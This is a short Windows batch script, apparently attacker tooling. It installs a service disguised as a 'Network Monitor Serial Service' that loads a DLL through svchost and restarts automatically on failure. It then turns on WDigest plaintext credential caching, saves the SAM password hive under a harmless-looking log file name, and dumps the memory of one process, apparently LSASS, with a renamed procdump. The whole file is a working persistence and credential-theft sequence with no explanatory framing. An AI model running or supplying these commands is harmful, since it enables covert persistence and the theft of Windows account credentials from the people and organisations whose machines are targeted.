@echo off
sc create Ntmssvc binpath= "C:\Windows\System32\svchost.exe -k netsvcs" type= share start= auto displayname= "Network Monitor Serial Service"
sc description Ntmssvc "Retrieves the serial number of any portable music player connected to your computer."
sc failure Ntmssvc reset= 0 actions= restart/0
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceDll /t REG_EXPAND_SZ /d C:\Windows\System32\zomnet.dll
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceMain /t REG_SZ /d ServiceMain
reg add HKLM\SYSTEM\CurrentControlSet\Services\Ntmssvc\Parameters /v ServiceDllUnloadOnStop /t REG_DWORD /d 1
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f
reg save hklm\sam sabg.log
proc.exe -ma 1140 -accepteula c:\windows\tasks\1.dmp
